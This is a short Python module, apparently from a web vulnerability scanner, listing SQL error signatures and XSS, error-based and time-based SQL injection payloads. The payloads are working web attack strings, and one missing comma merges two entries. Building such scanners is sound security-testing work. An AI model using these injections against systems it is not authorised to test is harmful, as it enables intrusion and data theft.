"""
Thư viện Payloads và Signatures cho việc phát hiện.
"""

# Dấu hiệu lỗi SQL (signatures)
SQLI_ERRORS = [
    'you have an error in your sql syntax',
    'warning: mysql',
    'unclosed quotation mark after the character string',
    'quoted string not properly terminated',
    'sql server',
    'oracle error',
    'odbc driver',
    'microsoft jet database engine',
    'exception occurred'
]

# Payloads cho Reflected XSS
XSS_PAYLOADS = [
    '"/><script>__INJECT__</script>',
    "'><script>__INJECT__</script>",
    '<svg/onload=__INJECT__>',
    '<img src=x onerror=__INJECT__>',
    '"><a onmouseover=__INJECT__>XSS</a>'
]

# Payloads cho Error-based SQLi
SQLI_PAYLOADS = [
    "'",
    '"',
    "\\",
    "'"
    "' OR '1'='1",
    '" OR "1"="1',
    "' OR '1'='1' -- ",
    "' OR '1'='1' /* ",
    "'))",
    "((",
]

# Payloads cho Time-based SQLi
TIME_SLI_PAYLOADS = [
    "' OR SLEEP(5) -- ",
    '" OR SLEEP(5) -- ',
    "' AND SLEEP(5) -- ",
    "'; SELECT PG_SLEEP(5)--", # PostgreSQL
    "' WAITFOR DELAY '0:0:5'--", # MSSQL
]

# Chuỗi đánh dấu (Marker) duy nhất cho XSS
XSS_TEST_STRING = 'AUTOWEBSCANNER_TEST_MARKER'